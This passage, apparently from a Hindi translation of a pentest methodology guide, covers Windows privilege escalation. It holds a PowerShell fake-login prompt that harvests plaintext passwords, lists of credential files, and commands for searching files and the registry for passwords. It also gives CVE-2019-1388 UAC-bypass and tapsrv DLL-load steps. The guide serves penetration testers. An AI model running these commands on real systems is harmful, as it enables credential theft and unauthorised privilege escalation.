$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**क्रेडेंशियल वाले संभावित फ़ाइल नाम**

ज्ञात फ़ाइलें जिनमें कुछ समय पहले **पासवर्ड** **सादे-पाठ** या **Base64** में होते थे

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Password Safe एक्सटेंशन के बिना फ़ाइल-नाम सूची का रूपांतर

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3 डेटाबेस में आम तौर पर `.psafe3` एक्सटेंशन होता है। मिलते-जुलते फ़ाइल नाम को एन्क्रिप्टेड वॉल्ट का संभावित सुराग मानें; फ़ाइल मौजूद होने से यह सिद्ध नहीं होता कि आप उसे पढ़ सकते हैं, अनलॉक कर सकते हैं या उसमें संग्रहीत क्रेडेंशियल इस्तेमाल कर सकते हैं। ऐसी फ़ाइलें कहाँ संग्रहीत हैं, इसकी समीक्षा करते समय उन उपयोगकर्ता प्रोफ़ाइलों और कॉन्फ़िगर किए गए फ़ाइल-साझाकरण रूटों की जाँच करें जिन तक पहुँच उपलब्ध है।

पठनीय KeePass `.kdbx` भी केवल एन्क्रिप्टेड वॉल्ट का एक सुराग है। इसे अनलॉक करने के लिए वास्तविक मास्टर पासवर्ड और कॉन्फ़िगर की गई कोई भी की-फ़ाइल या खाता-आधारित सत्यापन जानकारी आवश्यक है। यदि अधिकृत समीक्षा में किसी प्रविष्टि में LM:NT हैश की जोड़ी मिलती है, तो [हैश-पास-द-हैश](../ntlm/README.md#pass-the-hash) पर विचार करने से पहले बताए गए खाते की पुष्टि करें और जाँचें कि NT हैश अद्यतित है और लक्ष्य की NTLM सेवा उसे स्वीकार करती है या नहीं। वॉल्ट की किसी प्रविष्टि से अपने आप Administrator या SYSTEM अधिकार नहीं मिलते; रिमोट सेवा तक पहुँच, खाते के अधिकार और सेवा चलाने का कोई अलग चरण भी उपलब्ध होना चाहिए। इन्वेंटरी में वॉल्ट का पथ और उसकी पठनीयता दर्ज होनी चाहिए, डेटाबेस या संग्रहीत क्रेडेंशियल मुद्रित नहीं करने चाहिए।

प्रस्तावित सभी फ़ाइलों में खोजें:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Password Safe एक्सटेंशन के बिना खोज-कमांड का रूपांतर

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>RecycleBin में क्रेडेंशियल

उसमें क्रेडेंशियल खोजने के लिए आपको Bin भी जाँचना चाहिए

डिलीट किए गए बैकअप और कॉन्फ़िगरेशन आर्काइव के साथ-साथ उन फ़ाइलों के लिए भी Recycle Bin की उन प्रविष्टियों की जाँच करें जिनके नाम में स्पष्ट रूप से क्रेडेंशियल का उल्लेख हो। काम का `.7z`, `.zip` या `.rar` बैकअप कई महीने पुराना हो सकता है और उसका फ़ाइल नाम सामान्य-सा हो सकता है। Windows मूल पथ और हटाए जाने का समय `$I` रिकॉर्ड में तथा हटाई गई फ़ाइल को उसकी जोड़ी वाली `$R` प्रविष्टि में संग्रहीत करता है; आर्काइव खोलने से पहले मेटाडेटा और वर्तमान पहचान की पढ़ने की पहुँच जाँचें। दृश्यता वॉल्यूम, उपयोगकर्ता SID और फ़ाइल अनुमतियों पर निर्भर करती है, इसलिए खाली सूची का अर्थ यह साबित नहीं होता कि पुनर्प्राप्त किया जा सकने वाला कोई बैकअप मौजूद नहीं है। आर्काइव के नाम को समीक्षा के संभावित उम्मीदवार के रूप में देखें, इस बात के प्रमाण के रूप में नहीं कि उसमें कोई मान्य गोपनीय जानकारी है।

पहुँच योग्य हटाई गई `.pfx` फ़ाइल **कोड-साइनिंग** का सुराग भी हो सकती है। यदि इसमें कोई सुलभ निजी कुंजी है, तो उस कुंजी से बदली हुई PowerShell स्क्रिप्ट पर हस्ताक्षर किए जा सकते हैं; [PowerShell को निजी कुंजी वाले कोड-साइनिंग प्रमाणपत्र की आवश्यकता होती है](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), और [AppLocker प्रकाशक नियम हस्ताक्षरकर्ता की पहचान और नियम का दायरा जाँचते हैं](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker)। खातों के बीच निष्पादन के लिए आवश्यक है कि वर्तमान पहचान ठीक उसी स्क्रिप्ट में बदलाव कर सके, कोई प्रभावी नियम स्क्रिप्ट और लक्ष्य खाते के लिए परिणामी हस्ताक्षर स्वीकार करे, और कोई शेड्यूल किया गया कार्य या अन्य उच्च-विशेषाधिकार वाला उपभोक्ता वास्तव में उसे चलाए। केवल `.pfx` फ़ाइलनाम, प्रमाणपत्र का विषय, या लिखने योग्य स्क्रिप्ट इस शृंखला को प्रमाणित नहीं करते। निजी-कुंजी सामग्री खोलने या कार्य शुरू करने से पहले मेटाडेटा, ACL, नीति और शेड्यूल किए गए कमांड की समीक्षा करें।

क्रेडेंशियल से जुड़े सुरागों के लिए सुलभ मैसेजिंग-क्लाइंट प्रोफ़ाइल डेटाबेस, नोट्स और प्राप्त फ़ाइलों की भी समीक्षा करें। BitLocker रिकवरी निर्यात HTML या TXT के रूप में, कभी-कभी नामित बैकअप आर्काइव के भीतर, संग्रहीत हो सकता है। ऐसी सामग्री किसी अलग एन्क्रिप्टेड डेटा वॉल्यूम तक पहुँच दे सकती है, जिसमें पुराने बैकअप हों; वॉल्यूम और आर्काइव का निरीक्षण केवल तभी करें जब इसकी अनुमति हो। यदि किसी बैकअप में `NTDS.dit` शामिल है, तो ऑफ़लाइन डोमेन क्रेडेंशियल रिकवरी के लिए मेल खाता `SYSTEM` हाइव भी आवश्यक है, जैसा कि [बैकअप और विशेषाधिकार-प्राप्त समूहों के वर्कफ़्लो](../active-directory-methodology/privileged-groups-and-token-privileges.md) में बताया गया है। केवल फ़ाइल नाम और लॉक किया हुआ वॉल्यूम यह प्रमाणित नहीं करते कि उपयोग योग्य रिकवरी कुंजी या डोमेन बैकअप मौजूद है।

कई प्रोग्रामों द्वारा सहेजे गए **पासवर्ड पुनर्प्राप्त** करने के लिए आप यह उपयोग कर सकते हैं: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>रजिस्ट्री के भीतर

**क्रेडेंशियल वाली अन्य संभावित रजिस्ट्री कुंजियाँ**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**रजिस्ट्री से OpenSSH कुंजियाँ निकालें।**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>ब्राउज़र का इतिहास

आपको उन डेटाबेस की जाँच करनी चाहिए जहाँ **Chrome या Firefox** के पासवर्ड संग्रहीत होते हैं।\
आपको उन डेटाबेस की जाँच करनी चाहिए जहाँ **Chrome, Edge या Firefox** के पासवर्ड संग्रहीत होते हैं।\
ब्राउज़र का इतिहास, बुकमार्क और पसंदीदा भी देखें; हो सकता है कि वहाँ कुछ **पासवर्ड संग्रहीत हों**।

वर्तमान उपयोगकर्ता की Edge की सामान्य **Default** प्रोफ़ाइल के लिए, `Login Data` यहाँ है: `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, जबकि `Local State` इसकी पैरेंट `User Data` डायरेक्टरी में है। [Microsoft डिफ़ॉल्ट प्रोफ़ाइल का स्थान बताता है](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); कोई दूसरी प्रोफ़ाइल या `UserDataDir` नीति इसका स्थान बदल सकती है। फ़ाइल का मौजूद होना केवल क्रेडेंशियल-स्टोर का एक सुराग है: पुष्टि करें कि फ़ाइलें पढ़ी जा सकती हैं, लागू उपयोगकर्ता का DPAPI संदर्भ या अन्य अधिकृत कुंजी सामग्री उपलब्ध है, और यह कि सहेजा गया लॉगिन किसी अधिक विशेषाधिकार वाले खाते का है या नहीं। केवल पथों की गणना करने के लिए डेटाबेस खोलना या डिक्रिप्ट किए गए पासवर्ड दिखाना आवश्यक नहीं है।

Firefox के लिए, [Mozilla के दस्तावेज़ों](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) के अनुसार, प्रोफ़ाइल की `key4.db` और `logins.json` क्रमशः कुंजी और एन्क्रिप्टेड लॉगिन वाली युग्मित फ़ाइलें हैं। इनका मौजूद होना केवल एक सुराग है: यह निष्कर्ष निकालने से पहले जाँचें कि दोनों फ़ाइलें पढ़ी जा सकती हैं या नहीं, उनमें सहेजी गई प्रविष्टियाँ हैं या नहीं, और क्या Primary Password कुंजी को सुरक्षित रखता है। यदि कोई पुनर्प्राप्त क्रेडेंशियल डोमेन खाते का है, तो उस खाते के प्रभावी समूह-नियंत्रण अधिकारों और समूह के [LAPS पासवर्ड पढ़ने या डिक्रिप्ट करने के अधिकारों](../active-directory-methodology/laps.md) की अलग-अलग समीक्षा करें; केवल ब्राउज़र आर्टिफ़ैक्ट किसी व्यवस्थापक तक पहुँच का मार्ग प्रमाणित नहीं करते।

ब्राउज़र से पासवर्ड निकालने के टूल:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM DLL को अधिलेखित करना**

**कंपोनेंट ऑब्जेक्ट मॉडल (COM)** Windows ऑपरेटिंग सिस्टम में निर्मित एक तकनीक है, जो विभिन्न भाषाओं के सॉफ़्टवेयर घटकों के बीच **आपसी संचार** की अनुमति देती है। प्रत्येक COM घटक की **पहचान क्लास ID (CLSID) के ज़रिए की जाती है** और प्रत्येक घटक एक या अधिक इंटरफ़ेस के ज़रिए कार्यक्षमता प्रदान करता है, जिनकी पहचान इंटरफ़ेस ID (IID) से की जाती है।

COM क्लास और इंटरफ़ेस रजिस्ट्री में क्रमशः **HKEY\CLASSES\ROOT\CLSID** और **HKEY\CLASSES\ROOT\Interface** के अंतर्गत परिभाषित होते हैं। यह रजिस्ट्री **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.** को मर्ज करके बनाई जाती है।

इस रजिस्ट्री के CLSID के अंदर आपको चाइल्ड रजिस्ट्री **InProcServer32** मिल सकती है, जिसमें **डिफ़ॉल्ट मान** होता है जो किसी **DLL** की ओर इंगित करता है, और **ThreadingModel** नाम का मान होता है, जो **Apartment** (सिंगल-थ्रेडेड), **Free** (मल्टी-थ्रेडेड), **Both** (सिंगल या मल्टी) या **Neutral** (थ्रेड न्यूट्रल) हो सकता है।

![ब्राउज़र इतिहास - COM DLL को अधिलेखित करना: इस रजिस्ट्री के CLSID के अंदर आपको चाइल्ड रजिस्ट्री InProcServer32 मिल सकती है, जिसमें DLL की ओर इंगित करने वाला डिफ़ॉल्ट मान और एक मान...](<../../images/image (729).png>)

मूल रूप से, यदि आप निष्पादित होने वाली किसी भी **DLL को अधिलेखित** कर सकते हैं, तो आप **विशेषाधिकार बढ़ा** सकते हैं, यदि उस DLL को किसी अन्य उपयोगकर्ता द्वारा निष्पादित किया जाना हो।

यह जानने के लिए कि हमलावर COM हाइजैकिंग का उपयोग स्थायित्व तंत्र के रूप में कैसे करते हैं, देखें:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**फ़ाइलों और रजिस्ट्री में सामान्य पासवर्ड खोजें**

**फ़ाइल की सामग्री खोजें**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**किसी खास फ़ाइल नाम वाली फ़ाइल खोजें**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**कुंजी नाम और पासवर्ड के लिए रजिस्ट्री खोजें**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>पासवर्ड खोजने वाले टूल

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **एक msf** प्लगइन है। मैंने यह प्लगइन बनाया है ताकि पीड़ित सिस्टम में क्रेडेंशियल खोजने वाले हर Metasploit POST मॉड्यूल को **अपने आप चलाया जा सके**।\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) इस पेज पर बताए गए पासवर्ड वाले सभी फ़ाइलों को अपने आप खोजता है।\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) सिस्टम से पासवर्ड निकालने का एक और बेहतरीन टूल है।

[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) एक ऐसा टूल है जो कई टूल के **सेशन**, **यूज़रनेम** और **पासवर्ड** खोजता है, जो यह डेटा साधारण टेक्स्ट में सहेजते हैं (PuTTY, WinSCP, FileZilla, SuperPuTTY और RDP)।

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>लीक हुए हैंडलर

कल्पना करें कि **SYSTEM के रूप में चल रही कोई प्रक्रिया एक नई प्रक्रिया खोलती है** (`OpenProcess()`) और उसे **पूर्ण पहुँच** देती है। वही प्रक्रिया **एक नई प्रक्रिया भी बनाती है** (`CreateProcess()`), जिसे **कम विशेषाधिकार प्राप्त होते हैं, लेकिन वह मुख्य प्रक्रिया के सभी खुले हैंडल विरासत में लेती है**।\
फिर, यदि आपके पास **कम विशेषाधिकार वाली प्रक्रिया तक पूर्ण पहुँच** है, तो आप `OpenProcess()` से बनाई गई **विशेषाधिकार प्राप्त प्रक्रिया के खुले हैंडल** को हासिल कर सकते हैं और **शेलकोड इंजेक्ट कर सकते हैं**।\
[इस भेद्यता का **पता लगाने और उसका फायदा उठाने के तरीके** के बारे में अधिक जानकारी के लिए यह उदाहरण पढ़ें।](leaked-handle-exploitation.md)\
[विभिन्न अनुमति स्तरों (सिर्फ़ पूर्ण पहुँच नहीं) के साथ विरासत में मिले प्रक्रियाओं और थ्रेड्स के अधिक खुले हैंडल की जाँच और दुरुपयोग करने के तरीके की अधिक संपूर्ण व्याख्या के लिए **यह अन्य पोस्ट पढ़ें**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/)।

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>नेम्ड पाइप क्लाइंट प्रतिरूपण

साझा मेमोरी सेगमेंट, जिन्हें **पाइप** कहा जाता है, प्रक्रियाओं के बीच संचार और डेटा स्थानांतरण को सक्षम करते हैं।

Windows में **नामित पाइप** नाम की एक सुविधा उपलब्ध है, जिससे असंबंधित प्रक्रियाएँ अलग-अलग नेटवर्क पर भी डेटा साझा कर सकती हैं। यह क्लाइंट/सर्वर संरचना जैसी होती है, जिसमें भूमिकाएँ **नामित पाइप सर्वर** और **नामित पाइप क्लाइंट** के रूप में परिभाषित होती हैं।

जब कोई **क्लाइंट** पाइप के माध्यम से डेटा भेजता है, तो पाइप स्थापित करने वाला **सर्वर** **क्लाइंट** की **पहचान अपनाने** में सक्षम होता है, बशर्ते उसके पास आवश्यक **SeImpersonate** अधिकार हों। ऐसी **विशेषाधिकार प्राप्त प्रक्रिया** की पहचान करना, जो ऐसे पाइप के माध्यम से संचार करती हो जिसकी आप नकल कर सकते हैं, **अधिक विशेषाधिकार प्राप्त करने** का अवसर देता है—जब वह प्रक्रिया आपके स्थापित किए गए पाइप के साथ इंटरैक्ट करे, तब उसकी पहचान अपनाकर। ऐसा हमला करने के निर्देशों के लिए उपयोगी गाइड [**यहाँ**](named-pipe-client-impersonation.md) और [**यहाँ**](#from-high-integrity-to-system) मिल सकते हैं।

इसके अलावा, निम्नलिखित टूल आपको **Burp जैसे टूल से नेम्ड पाइप संचार को इंटरसेप्ट करने की सुविधा देता है:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **और यह टूल प्रिविलेज एस्केलेशन के मौके खोजने के लिए सभी पाइप की सूची देखने और उन्हें जाँचने की सुविधा देता है** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv के ज़रिए रिमोट DWORD लेखन से RCE

सर्वर मोड में Telephony सेवा (TapiSrv) `\\pipe\\tapsrv` (MS-TRP) को एक्सपोज़ करती है। दूरस्थ रूप से प्रमाणित क्लाइंट, मेलस्लॉट-आधारित एसिंक्रोनस इवेंट पथ का दुरुपयोग करके `ClientAttach` को `NETWORK SERVICE` द्वारा लिखी जा सकने वाली किसी भी मौजूदा फ़ाइल में मनमाना **4-बाइट लेखन** करने के लिए इस्तेमाल कर सकता है, फिर Telephony एडमिन अधिकार प्राप्त करके सेवा के रूप में मनमानी DLL लोड कर सकता है। पूरा क्रम:

- `ClientAttach` में `pszDomainUser` को लिखने योग्य मौजूदा पथ पर सेट करें → सेवा उसे `CreateFileW(..., OPEN_EXISTING)` के ज़रिए खोलती है और एसिंक्रोनस इवेंट लेखन के लिए उसका उपयोग करती है।
- हर इवेंट, `Initialize` से हमलावर-नियंत्रित `InitContext` को उस हैंडल पर लिखता है। `LRegisterRequestRecipient` (`Req_Func 61`) से एक लाइन ऐप रजिस्टर करें, `TRequestMakeCall` (`Req_Func 121`) ट्रिगर करें, `GetAsyncEvents` (`Req_Func 0`) से प्राप्त करें, फिर दोबारा निश्चित रूप से लिखने के लिए रजिस्ट्रेशन रद्द करें/शटडाउन करें।
- `C:\Windows\TAPI\tsec.ini` में `[TapiAdministrators]` के तहत अपना नाम जोड़ें, फिर से कनेक्ट करें, और मनमाना DLL पथ देकर `GetUIDllName` कॉल करें, ताकि `NETWORK SERVICE` के रूप में `TSPI_providerUIIdentify` निष्पादित हो।

अधिक जानकारी:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>विविध

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Windows में सामग्री निष्पादित कर सकने वाले फ़ाइल एक्सटेंशन

यह पेज देखें **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Markdown रेंडरर के ज़रिए प्रोटोकॉल हैंडलर / ShellExecute का दुरुपयोग

`ShellExecuteExW` को भेजे गए क्लिक करने योग्य Markdown लिंक खतरनाक URI हैंडलर (`file:`, `ms-appinstaller:` या कोई भी पंजीकृत स्कीम) सक्रिय कर सकते हैं और हमलावर द्वारा नियंत्रित फ़ाइलों को वर्तमान उपयोगकर्ता के रूप में चला सकते हैं। देखें:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**पासवर्ड के लिए कमांड लाइन की निगरानी**

किसी उपयोगकर्ता के रूप में शेल मिलने पर, निर्धारित कार्य या अन्य प्रक्रियाएँ चल रही हो सकती हैं जो **कमांड लाइन पर क्रेडेंशियल भेजती हैं**। नीचे दी गई स्क्रिप्ट हर दो सेकंड में प्रक्रिया की कमांड लाइन कैप्चर करती है और वर्तमान स्थिति की तुलना पिछली स्थिति से करके कोई भी अंतर दिखाती है।

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>प्रक्रियाओं से पासवर्ड चुराना

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>कम विशेषाधिकार वाले उपयोगकर्ता से NT\AUTHORITY SYSTEM तक (CVE-2019-1388) / UAC बायपास

यदि आपको ग्राफ़िकल इंटरफ़ेस (कंसोल या RDP के माध्यम से) तक पहुँच है और UAC सक्षम है, तो Microsoft Windows के कुछ संस्करणों में किसी गैर-विशेषाधिकार प्राप्त उपयोगकर्ता से टर्मिनल या "NT\AUTHORITY SYSTEM" जैसी कोई अन्य प्रक्रिया चलाना संभव है।

इससे उसी भेद्यता का उपयोग करके एक ही समय में विशेषाधिकार बढ़ाना और UAC को बायपास करना संभव हो जाता है। इसके अतिरिक्त, कुछ भी इंस्टॉल करने की आवश्यकता नहीं होती और इस प्रक्रिया में उपयोग की गई बाइनरी Microsoft द्वारा जारी और हस्ताक्षरित है।

प्रभावित सिस्टमों में से कुछ ये हैं:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

इस भेद्यता का फायदा उठाने के लिए, ये चरण पूरे करना आवश्यक है:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

सभी आवश्यक फ़ाइलें और जानकारी निम्नलिखित GitHub रिपॉज़िटरी में उपलब्ध हैं:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Administrator के मध्यम से उच्च अखंडता स्तर तक / UAC बायपास

**अखंडता स्तरों के बारे में जानने के लिए** इसे पढ़ें:


{{#ref}}
integrity-levels.md
{{#endref}}

फिर **UAC और UAC बायपास के बारे में जानने के लिए इसे पढ़ें:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>सेवा-प्रदत्त रूट में डायरेक्टरी जंक्शन अपलोड करना

कोई एप्लिकेशन अनुमान लगाने योग्य अपलोड सबडायरेक्टरी बना सकता है, उसमें कॉलर द्वारा दिया गया फ़ाइल नाम लिख सकता है और फिर फ़ाइल को प्रोसेस कर सकता है। यदि कम विशेषाधिकार वाला उपयोगकर्ता सर्वर-साइड लेखन से पहले उस सबडायरेक्टरी को हटाकर उसकी जगह NTFS जंक्शन रख सकता है, तो लेखन जंक्शन का अनुसरण करते हुए वेब-सेव्ड डायरेक्टरी में जा सकता है। यदि सर्वर उस फ़ाइल प्रकार को चलाता है, तो वहाँ रखी गई स्क्रिप्ट वेब-सेवा की पहचान के रूप में चल सकती है। यह एप्लिकेशन-विशिष्ट मनमाना-लेखन की सीमा है; केवल लिखने योग्य अपलोड डायरेक्टरी या मौजूदा जंक्शन होना इसका प्रमाण नहीं है।

